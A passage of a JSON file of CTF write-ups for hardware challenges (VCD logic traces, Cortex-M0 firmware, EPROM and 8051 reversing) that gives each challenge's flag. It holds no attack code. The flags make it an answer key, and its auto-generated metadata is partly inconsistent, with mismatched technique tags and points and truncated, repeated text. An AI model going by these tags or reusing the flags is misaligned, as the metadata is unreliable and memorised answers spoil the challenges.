  {
    "id": "hardware-feral-circuit-hardware-200-pts-author-jesuskixd",
    "slug": "feral-circuit-hardware-200-pts-author-jesuskixd",
    "title": "Feral Circuit (Hardware, 200 pts, Author: jesuskixd)",
    "category": "Hardware",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{feral_circuit_73fbfc602356d5cc79253748c5511ec1}",
    "techniques": [
      "VCD / Logic Trace",
      "DSP / Audio"
    ],
    "summary": "Approach-First Hardware & Cryptographic Transport Analysis: VCD Scope Triage, Fault-Tolerant Bus Calibration, CRC32 Dispatch Recovery & 55-Record Chained FWR3 Archive",
    "objective": "Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification:\n1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract.\n2. Fault-Tolerant Bus Calibration (MODE 0): Use MODE 0 rising-edge (REF, BUS) pairs to statistically recover the fixed wire permutation and polarity inversion despite up to 11 faulty probe bits per channel.",
    "triage": "Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptographic key-derivation domain ('FC'), and FWR3 sub-record layout. Sampling on rising CLK edges (prev_clk == 0 and val == 1 on signal A) yields 49,382 clock cycles partitioned cleanly across three MODE values.",
    "approach": "Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification:\n1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract.\n2. Fault-Tolerant Bus Calibration (MODE 0): Use MODE 0 rising-edge (REF, BUS) pairs to statistically recover the fixed wire permutation and polarity inversion despite up to 11 faulty probe bits per channel.\n3. Anchor Recovery & Integrity Gate (MODE 1): Apply the inverse mapping to the 57 MODE 1 BUS bytes and validate the recovered UTF-8 dispatch string against anchor_crc32 (1085955926).",
    "keySteps": [
      "Approach-First Methodology & Architecture: Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow ",
      "VCD Scope Triage & CONTROL Contract: Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptogr",
      "Step-by-Step Technical Walkthrough: 4.1 MODE 0 — Fault-Tolerant Bus Calibration (80 Samples)",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain.\nFigure 6.2 — User-Provided Verification Screenshot showing the recovered terminal flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "VCD / Logic Trace",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Feral Circuit (Hardware, 200 pts, Author: jesuskixd)"
      }
    ],
    "markdown": "# Feral Circuit (Hardware, 200 pts, Author: jesuskixd)\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** VCD / Logic Trace, DSP / Audio\n\n## Objective\nFeral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification:\n1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract.\n2. Fault-Tolerant Bus Calibration (MODE 0): Use MODE 0 rising-edge (REF, BUS) pairs to statistically recover the fixed wire permutation and polarity inversion despite up to 11 faulty probe bits per channel.\n\n## Triage & Recon\nInspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptographic key-derivation domain ('FC'), and FWR3 sub-record layout. Sampling on rising CLK edges (prev_clk == 0 and val == 1 on signal A) yields 49,382 clock cycles partitioned cleanly across three MODE values.\n\n## Core Approach\nFeral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification:\n1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract.\n2. Fault-Tolerant Bus Calibration (MODE 0): Use MODE 0 rising-edge (REF, BUS) pairs to statistically recover the fixed wire permutation and polarity inversion despite up to 11 faulty probe bits per channel.\n3. Anchor Recovery & Integrity Gate (MODE 1): Apply the inverse mapping to the 57 MODE 1 BUS bytes and validate the recovered UTF-8 dispatch string against anchor_crc32 (1085955926).\n\n## Key Steps\n1. Approach-First Methodology & Architecture: Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow \n2. VCD Scope Triage & CONTROL Contract: Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptogr\n3. Step-by-Step Technical Walkthrough: 4.1 MODE 0 — Fault-Tolerant Bus Calibration (80 Samples)\n4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain.\n\n## Verified Flag\n```text\nBYPASS_CTF{feral_circuit_73fbfc602356d5cc79253748c5511ec1}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain.\nFigure 6.2 — User-Provided Verification Screenshot showing the recovered terminal flag.\n"
  },
  {
    "id": "hardware-firefly-pager",
    "slug": "firefly-pager",
    "title": "Firefly Pager",
    "category": "Hardware",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{F0LLOW_THE_C4LL_GR4PH}",
    "techniques": [
      "RSA",
      "VCD / Logic Trace",
      "ELF / Binary RE"
    ],
    "summary": "> A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine inside prod",
    "objective": "> A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine inside produces the device's one-time code. Another routine, sitting right next to it and just as polished, produces nothing that is ever sent anywhere -- but it looks exactly like the real thing if you stop reading too early. > > Find the code that is actually reached from reset, not the code that merely compiles. > > Target: `handout/firefly_pager.bin` -- a raw ARM Cortex-M0 (Thumb) firmware image, no OS, no symbols. Load address `0x0`. There is no real hardware for this: reverse it statically, or emulate it (Ghidra + emula",
    "triage": "Analyzed provided Hardware artifacts.",
    "approach": "#### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The challenge tests static control-flow/data-flow analysis from the reset vector to distinguish between a decoy routine whose output is discarded on the stack and the real ARX-based stream cipher routine whose output is written byte-by-byte to the MMIO transmit register at `0x40000000`. #### Tools Used - Linux utilities: `ls`, `unzip`, `xxd`, `objdump` (checked targets; x86-64 only, no ARM target installed) - Python 3 standard library: `struct` (custom ARMv6-M Thumb-1 disassembler and behavioral emulator) Note: `arm-none-eabi-objd",
    "keySteps": [
      "BYPASS CTF 2026 — Recovered Technical Writeups: > > File Naming Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` file in the workspace already contains the recovered writeup for a separate conversation (`Overl",
      "1. firefly pager: Points: 150 Author: Jack Sparrow",
      "Challenge Description: > A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine i",
      "Solution: #### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The ch",
      "0x0018(r0=&s[0], r1=&s[1], r2=&s[2], r3=&s[3]): s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0] ^ s[3], 16) s[2] = (s[2] + s[3]) & M s[1] = rotl(s[2] ^ s[1], 12) s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0] ^ s[3], 8) s[2] = (s"
    ],
    "codeSnippet": "0008: f000 f876  bl      0x00f8\n000c: e7fe       b       0x000c\n...\n0010: 2320       movs    r3, #0x20          ; rotl(r0, r1) helper\n0012: 1a5b       subs    r3, r3, r1\n0014: 41d8       rors    r0, r3\n0016: 4770       bx      lr\n...\n0078: b510       push    {r4, lr}           ; decoy XOR routine (reads @0x0164, len 0x1c)\n...\n0098: b57f       push    {r0, r1, r2, r3, r4, r5, r6, lr}  ; real ARX stream cipher\n...\n00f8: b530       push    {r4, r5, lr}       ; main()\n...\n0128: a901       add     r1, sp, #0x4       ; decoy output -> sp+0x4 (unused)\n012a: ad08       add     r5, sp, #0x20      ; keystream buffer -> sp+0x20\n012c: f7ff ffa4  bl      0x0078\n0130: 0029       lsls    r1, r5, #0\n0132: 0020       lsls    r0, r4, #0\n0134: f7ff ffb0  bl      0x0098\n0138: 2300       movs    r3, #0x0\n013a: 4c09       ldr     r4, [pc, #0x24]  ; @0x0160 = 0x00000180\n013c: a911       add     r1, sp, #0x44      ; decrypted flag -> sp+0x44\n013e: 5d1a       ldrb    r2, [r3, r4]\n0140: 5ce8       ldrb    r0, [r5, r3]\n0142: 4042       eors    r2, r0\n0144: 545a       strb    r2, [r3, r1]\n0146: 3301       adds    r3, #0x1\n0148: 2b21       cmp     r3, #0x21\n014a: d1f8       bne     0x013e\n014c: 2280       movs    r2, #0x80\n014e: 2300       movs    r3, #0x0\n0150: 05d2       lsls    r2, r2, #23        ; r2 = 0x40000000\n0152: 5cc8       ldrb    r0, [r1, r3]       ; read from sp+0x44\n0154: 3301       adds    r3, #0x1\n0156: 6010       str     r0, [r2, #0x0]     ; transmit byte to 0x40000000\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "- Official Challenge Category: Not explicitly stated in the original challenge prompt (classified here as Reverse Engineering based on the firmware analysis task).",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "VCD / Logic Trace",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Pager"
      }
    ],
    "markdown": "# Firefly Pager\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, VCD / Logic Trace, ELF / Binary RE\n\n## Objective\n> A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine inside produces the device's one-time code. Another routine, sitting right next to it and just as polished, produces nothing that is ever sent anywhere -- but it looks exactly like the real thing if you stop reading too early. > > Find the code that is actually reached from reset, not the code that merely compiles. > > Target: `handout/firefly_pager.bin` -- a raw ARM Cortex-M0 (Thumb) firmware image, no OS, no symbols. Load address `0x0`. There is no real hardware for this: reverse it statically, or emulate it (Ghidra + emula\n\n## Triage & Recon\nAnalyzed provided Hardware artifacts.\n\n## Core Approach\n#### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The challenge tests static control-flow/data-flow analysis from the reset vector to distinguish between a decoy routine whose output is discarded on the stack and the real ARX-based stream cipher routine whose output is written byte-by-byte to the MMIO transmit register at `0x40000000`. #### Tools Used - Linux utilities: `ls`, `unzip`, `xxd`, `objdump` (checked targets; x86-64 only, no ARM target installed) - Python 3 standard library: `struct` (custom ARMv6-M Thumb-1 disassembler and behavioral emulator) Note: `arm-none-eabi-objd\n\n## Key Steps\n1. BYPASS CTF 2026 — Recovered Technical Writeups: > > File Naming Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` file in the workspace already contains the recovered writeup for a separate conversation (`Overl\n2. 1. firefly pager: Points: 150 Author: Jack Sparrow\n3. Challenge Description: > A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still \"transmits\", and the Fireflies clearly trusted it with something. One routine i\n4. Solution: #### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The ch\n5. 0x0018(r0=&s[0], r1=&s[1], r2=&s[2], r3=&s[3]): s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0] ^ s[3], 16) s[2] = (s[2] + s[3]) & M s[1] = rotl(s[2] ^ s[1], 12) s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0] ^ s[3], 8) s[2] = (s\n\n## Solve Script / Commands\n```python\n0008: f000 f876  bl      0x00f8\n000c: e7fe       b       0x000c\n...\n0010: 2320       movs    r3, #0x20          ; rotl(r0, r1) helper\n0012: 1a5b       subs    r3, r3, r1\n0014: 41d8       rors    r0, r3\n0016: 4770       bx      lr\n...\n0078: b510       push    {r4, lr}           ; decoy XOR routine (reads @0x0164, len 0x1c)\n...\n0098: b57f       push    {r0, r1, r2, r3, r4, r5, r6, lr}  ; real ARX stream cipher\n...\n00f8: b530       push    {r4, r5, lr}       ; main()\n...\n0128: a901       add     r1, sp, #0x4       ; decoy output -> sp+0x4 (unused)\n012a: ad08       add     r5, sp, #0x20      ; keystream buffer -> sp+0x20\n012c: f7ff ffa4  bl      0x0078\n0130: 0029       lsls    r1, r5, #0\n0132: 0020       lsls    r0, r4, #0\n0134: f7ff ffb0  bl      0x0098\n0138: 2300       movs    r3, #0x0\n013a: 4c09       ldr     r4, [pc, #0x24]  ; @0x0160 = 0x00000180\n013c: a911       add     r1, sp, #0x44      ; decrypted flag -> sp+0x44\n013e: 5d1a       ldrb    r2, [r3, r4]\n0140: 5ce8       ldrb    r0, [r5, r3]\n0142: 4042       eors    r2, r0\n0144: 545a       strb    r2, [r3, r1]\n0146: 3301       adds    r3, #0x1\n0148: 2b21       cmp     r3, #0x21\n014a: d1f8       bne     0x013e\n014c: 2280       movs    r2, #0x80\n014e: 2300       movs    r3, #0x0\n0150: 05d2       lsls    r2, r2, #23        ; r2 = 0x40000000\n0152: 5cc8       ldrb    r0, [r1, r3]       ; read from sp+0x44\n0154: 3301       adds    r3, #0x1\n0156: 6010       str     r0, [r2, #0x0]     ; transmit byte to 0x40000000\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{F0LLOW_THE_C4LL_GR4PH}\n```\n\n## Takeaway\n- Official Challenge Category: Not explicitly stated in the original challenge prompt (classified here as Reverse Engineering based on the firmware analysis task).\n"
  },
  {
    "id": "hardware-saint-mary-s-circuit-hardware-150-pts-author-jasuskixd",
    "slug": "saint-mary-s-circuit-hardware-150-pts-author-jasuskixd",
    "title": "Saint Mary's Circuit (Hardware, 150 pts, Author: jasuskixd)",
    "category": "Hardware",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_pul53_r3fu53d_70_d13}",
    "techniques": [
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC",
      "VCD / Logic Trace",
      "Heap / ROP Pwn"
    ],
    "summary": "Approach-First Hardware & Digital Logic Forensics: CONFIG9/SEALED9 Hamming(12,8) Unwrapping, stage2.vcd Bus Calibration & 21-Record Chained FWR3 Solving",
    "objective": "Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_Marys_Circuit.vcd). An approach-first workflow peels back three nested transport layers while reusing 12 existing FWR3 solvers from Ferrite_Cathedral/solver.py alongside 8 custom solvers: (1) Layer 1 (CONFIG9 / SEALED9) recovers per-module 12-bit masks and wiring maps across 16 modules, applies Gray-code reordering and Hamming(12,8) ECC (126 single-bit fixes), unwraps a 384-hex token, and decrypts SEALED9 (HMAC-SHA256 CTR + zlib) into stage2.vcd (2,621,185 bytes); (2) Layer 2 (CONTROL in stage2.vcd) calibrates an 8-bit scrambled bus via MODE 0 (80 samples, 11 mismatches), verifies MODE 1 dispatch DISPATCH-23C8802C1B0D8781FA036B3E47C39487102BAC16EC44EFC9 (CRC32 387032387), and extracts 21 length-prefixed FWR3 records from MODE 2 (283,735 bytes); and (3) Layer 3 chains SHAKE256('QC' || uint32_be(seq) || prev) + zlib across Records 1–21 to recover BYPASS_CTF{7h3_pul53_r3fu53d_70_d13}.",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the recovered flag.",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the recovered flag.",
    "keySteps": [
      "Executive Summary: Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_M",
      "Step-by-Step Technical Walkthrough: 3.1 Layer 1 — CONFIG9 Calibration, Hamming(12,8) & SEALED9 Decryption",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.",
      "Lessons Learned: Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py."
    ],
    "codeSnippet": "",
    "takeaway": "Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.\nClock Skew & Pre-ECC Ordering: Always check for clock-skew factors (e.g., 0.975 on Spectrum Card) and Gray-code ordering before applying ECC decoders like Hamming(12,8).\nLayer-by-Layer Integrity Gates: Validate intermediate layer artifacts (stage2.vcd SHA-256 and MODE 1 CRC32) before debugging downstream chains.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Saint Mary's Circuit (Hardware, 150 pts, Author: jasuskixd)"
      }
    ],
    "markdown": "# Saint Mary's Circuit (Hardware, 150 pts, Author: jasuskixd)\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** GF(2) / Linear Algebra, Reed-Solomon / ECC, VCD / Logic Trace, Heap / ROP Pwn\n\n## Objective\nSaint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_Marys_Circuit.vcd). An approach-first workflow peels back three nested transport layers while reusing 12 existing FWR3 solvers from Ferrite_Cathedral/solver.py alongside 8 custom solvers: (1) Layer 1 (CONFIG9 / SEALED9) recovers per-module 12-bit masks and wiring maps across 16 modules, applies Gray-code reordering and Hamming(12,8) ECC (126 single-bit fixes), unwraps a 384-hex token, and decrypts SEALED9 (HMAC-SHA256 CTR + zlib) into stage2.vcd (2,621,185 bytes); (2) Layer 2 (CONTROL in stage2.vcd) calibrates an 8-bit scrambled bus via MODE 0 (80 samples, 11 mismatches), verifies MODE 1 dispatch DISPATCH-23C8802C1B0D8781FA036B3E47C39487102BAC16EC44EFC9 (CRC32 387032387), and extracts 21 length-prefixed FWR3 records from MODE 2 (283,735 bytes); and (3) Layer 3 chains SHAKE256('QC' || uint32_be(seq) || prev) + zlib across Records 1–21 to recover BYPASS_CTF{7h3_pul53_r3fu53d_70_d13}.\n\n## Triage & Recon\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the recovered flag.\n\n## Core Approach\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the recovered flag.\n\n## Key Steps\n1. Executive Summary: Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_M\n2. Step-by-Step Technical Walkthrough: 3.1 Layer 1 — CONFIG9 Calibration, Hamming(12,8) & SEALED9 Decryption\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain.\n4. Lessons Learned: Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_pul53_r3fu53d_70_d13}\n```\n\n## Takeaway\nSolver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.\nClock Skew & Pre-ECC Ordering: Always check for clock-skew factors (e.g., 0.975 on Spectrum Card) and Gray-code ordering before applying ECC decoders like Hamming(12,8).\nLayer-by-Layer Integrity Gates: Validate intermediate layer artifacts (stage2.vcd SHA-256 and MODE 1 CRC32) before debugging downstream chains.\n"
  },
  {
    "id": "hardware-the-last-witness-hardware-250-pts",
    "slug": "the-last-witness-hardware-250-pts",
    "title": "The Last Witness (Hardware, 250 pts)",
    "category": "Hardware",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{9a549df95f703b1ba88fcc1f1137edc48697ca629dc99dc12a2ce4c726b2729f}",
    "techniques": [
      "GF(2) / Linear Algebra",
      "RANSAC",
      "VCD / Logic Trace",
      "Heap / ROP Pwn"
    ],
    "summary": "Approach-First Embedded Hardware Forensics: 27C256 EPROM Pin Unscrambling, 8051 Firmware Reversing, VCD Duplicate-Frame Root-Cause Analysis & BBSRAM GF(2) Reconstruction",
    "objective": "The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, scope-2.vcd, SHA256SUMS.txt, and submission.txt). Recovering the flag requires four disciplined hardware-reversing stages: (1) unscrambling a swizzled 27C256 EPROM dump (reader.bin) via continuity/netlist pin mapping to obtain rom_clean.bin; (2) disassembling the 8051 firmware (dis8051.py) to uncover its diagnostic dump protocol (I2C U6/U7 matrix scan and 9-bit UART Mode 2 linear frames); (3) diagnosing and eliminating 7 conflicting duplicate (hdr, idx) frames per VCD capture (plus 14 spurious 0x31 frames) that caused an initial ~50% GF(2) contradiction; and (4) solving the remaining 6 bytes (a0..a5) against the 0xD2 summary and CRC-8 to reconstruct 32 BBSRAM samples (384 B) whose SHA-256 digest is the flag.\n2. 27C256 EPROM Pinout & 8051 Firmware Architecture\nUsing board.net, continuity.csv, and code-probe.csv, the scrambled 27C256 EPROM dump (reader.bin) is unswizzled into rom_clean.bin by inverting the physical data-bus and address-bus permutations:",
    "triage": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd, 0x0e], validating 35/35 BBSRAM records. Inverting the slot permutation ((serial_lo * 0x1D) + 0x13) & 0x3F and byte permutation (0x16A0) extracts 4 complete 8-sample groups (32 samples total).",
    "keySteps": [
      "Executive Summary: The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, sco",
      "VCD Decoding & Duplicate-Frame Contradiction Root Cause: Decoding scope-1.vcd and scope-2.vcd recovers 17/17 I2C transactions (M1, M2) and drift-compensated 9-bit UART Mode 2 frames. However, feeding all raw UART frames directly into the",
      "BBSRAM Solving & SHA-256 Packing Breakdown: Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Last Witness (Hardware, 250 pts)"
      }
    ],
    "markdown": "# The Last Witness (Hardware, 250 pts)\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, Heap / ROP Pwn\n\n## Objective\nThe Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, scope-2.vcd, SHA256SUMS.txt, and submission.txt). Recovering the flag requires four disciplined hardware-reversing stages: (1) unscrambling a swizzled 27C256 EPROM dump (reader.bin) via continuity/netlist pin mapping to obtain rom_clean.bin; (2) disassembling the 8051 firmware (dis8051.py) to uncover its diagnostic dump protocol (I2C U6/U7 matrix scan and 9-bit UART Mode 2 linear frames); (3) diagnosing and eliminating 7 conflicting duplicate (hdr, idx) frames per VCD capture (plus 14 spurious 0x31 frames) that caused an initial ~50% GF(2) contradiction; and (4) solving the remaining 6 bytes (a0..a5) against the 0xD2 summary and CRC-8 to reconstruct 32 BBSRAM samples (384 B) whose SHA-256 digest is the flag.\n2. 27C256 EPROM Pinout & 8051 Firmware Architecture\nUsing board.net, continuity.csv, and code-probe.csv, the scrambled 27C256 EPROM dump (reader.bin) is unswizzled into rom_clean.bin by inverting the physical data-bus and address-bus permutations:\n\n## Triage & Recon\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Core Approach\nSolving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd, 0x0e], validating 35/35 BBSRAM records. Inverting the slot permutation ((serial_lo * 0x1D) + 0x13) & 0x3F and byte permutation (0x16A0) extracts 4 complete 8-sample groups (32 samples total).\n\n## Key Steps\n1. Executive Summary: The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, sco\n2. VCD Decoding & Duplicate-Frame Contradiction Root Cause: Decoding scope-1.vcd and scope-2.vcd recovers 17/17 I2C transactions (M1, M2) and drift-compensated 9-bit UART Mode 2 frames. However, feeding all raw UART frames directly into the\n3. BBSRAM Solving & SHA-256 Packing Breakdown: Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd\n4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.\n\n## Verified Flag\n```text\nBYPASS_CTF{9a549df95f703b1ba88fcc1f1137edc48697ca629dc99dc12a2ce4c726b2729f}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n"
  },
  {
    "id": "miscellaneous-butter-fly",
    "slug": "butter-fly",
    "title": "Butter+Fly",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{YOu_GOt_FlaG}",
